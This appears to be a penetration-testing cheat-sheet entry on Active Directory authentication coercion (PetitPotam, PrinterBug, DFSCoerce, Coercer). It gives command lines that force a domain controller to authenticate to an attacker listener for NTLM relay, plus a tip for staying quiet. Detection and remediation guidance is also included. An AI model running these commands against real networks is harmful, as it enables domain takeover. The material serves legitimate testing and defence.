---
id: AD-COERCION
title: "Authentication Coercion (PetitPotam / PrinterBug / Coercer)"
category: active-directory
attack: ["T1187"]
platforms: ["linux", "windows", "network", "ad"]
tags: ["coercion", "petitpotam", "printerbug", "rpc", "ntlm"]
tools: ["petitpotam", "coercer", "krbrelayx", "dfscoerce", "netexec"]
risk: medium
---
# Authentication Coercion (PetitPotam / PrinterBug / Coercer)

> **ATT&CK:** T1187 · **Category:** Active Directory · **Platforms:** linux, windows, network, ad · **OPSEC risk:** medium

## Overview

Several Windows RPC interfaces expose methods that make the target connect back to an attacker-supplied UNC path, forcing it to authenticate with its machine account. Coercion is the trigger that feeds NTLM relay or unconstrained-delegation capture: coercing a domain controller to authenticate to a relay (to LDAP) or to an unconstrained host yields DC-level access. Multiple independent vectors exist (MS-EFSRPC/PetitPotam, MS-RPRN/PrinterBug, MS-DFSNM/DFSCoerce, MS-FSRVP) so patching one rarely closes them all.

## Commands

```bash
# Enumerate which coercion RPC methods and named pipes the target actually exposes before firing.
Coercer scan -u <USER> -p '<PASSWORD>' -d <DOMAIN> -t <TARGET>
# Coerce via EfsRpcOpenFileRaw (MS-EFSRPC); works unauthenticated against DCs that are missing the PetitPotam patch.
python3 PetitPotam.py -u <USER> -p '<PASSWORD>' -d <DOMAIN> <LISTENER_IP> <TARGET_DC_IP>
# Abuse the Print Spooler RPC (RpcRemoteFindFirstPrinterChangeNotificationEx) to coerce the target's machine account.
python3 printerbug.py <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> <LISTENER_IP>
# Coerce via the DFS Namespace service (MS-DFSNM); often succeeds when Spooler and EFSRPC are patched.
python3 dfscoerce.py -u <USER> -p '<PASSWORD>' -d <DOMAIN> <LISTENER_IP> <TARGET_DC>
# Fire every available coercion method at the target in one pass (loud).
Coercer coerce -u <USER> -p '<PASSWORD>' -d <DOMAIN> -t <TARGET> -l <LISTENER_IP>
# Trigger coercion through NetExec; capture the forced auth with Responder, ntlmrelayx or krbrelayx.
netexec smb <TARGET> -u <USER> -p '<PASSWORD>' -M coerce_plus -o LISTENER=<LISTENER_IP>
```

## Detection & OPSEC

coercion produces inbound RPC to the victim over named pipes (\PIPE\lsarpc or \PIPE\efsrpc for MS-EFSRPC, \PIPE\spoolss for MS-RPRN, \PIPE\netdfs for MS-DFSNM), visible as event 5145 (detailed file share access to IPC$ naming the pipe) and in RPC/ETW telemetry. The high-value signal is the resulting outbound authentication: the coerced machine (often a DC) authenticates to an unexpected host, i.e. 4624/4648 on the listener and an anomalous DC-sourced SMB/Kerberos connection to a workstation. Firing all methods with Coercer against a DC is noisy; a single targeted method (e.g. one DFSCoerce call) is quiet. Defender for Identity and most EDRs ship dedicated coercion detections.

## Remediation

Apply vendor patches (e.g. the PetitPotam/EFSRPC advisory updates) and disable the Print Spooler service on domain controllers and any server that does not print (kills PrinterBug). Deploy RPC filters (netsh rpc filter) to block the abused interface UUIDs for MS-EFSRPC, MS-RPRN and MS-DFSNM where operationally feasible. Because coercion's value is in relaying/capturing the forced authentication, break the downstream: require SMB signing, enable EPA, and eliminate unconstrained delegation so the coerced auth cannot be relayed or cached. Add Tier-0/privileged accounts to Protected Users and mark them 'sensitive and cannot be delegated', and alert on any domain-controller-initiated authentication to a non-DC host.

## References

- https://attack.mitre.org/techniques/T1187/
- https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications
- https://github.com/p0dalirius/Coercer

